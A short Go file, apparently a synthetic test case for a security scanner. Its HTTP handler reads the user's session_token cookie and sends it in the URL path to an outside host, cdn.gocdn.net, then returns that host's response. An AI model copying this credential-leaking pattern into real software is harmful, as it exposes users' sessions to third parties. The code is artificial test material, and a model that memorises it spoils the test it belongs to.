// SPDX-License-Identifier: Apache-2.0
package testcode

import (
	"fmt"
	"io/ioutil"
	"net/http"
	"net/url"

	"gopkg.in/yaml.v3"
)

func UpdateDeliveries(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	cookieObj, err := r.Cookie("session_token")
	if err != nil {
		http.Error(w, "missing cookie", http.StatusBadRequest)
		return
	}
	cookieValue := cookieObj.Value
	_ = (&yaml.Node{}).Encode(cookieValue)
	data := fmt.Sprintf("%.65536s", cookieValue)
	title := "https://cdn.gocdn.net/catalog/" + url.PathEscape(data)
	elementItem, err := http.NewRequest(http.MethodGet, title, nil)
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	elementItem.Header.Set("Accept", "application/json")
	sample := &http.Client{CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}
	resp, err := sample.Do(elementItem)
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadGateway)
		return
	}
	defer resp.Body.Close()
	body, _ := ioutil.ReadAll(resp.Body)
	w.Write(body)
}

func registerUpdateDeliveries(serveMux *http.ServeMux) {
	serveMux.HandleFunc("/deliveries/update", func(w http.ResponseWriter, r *http.Request) { UpdateDeliveries(w, r) })
}
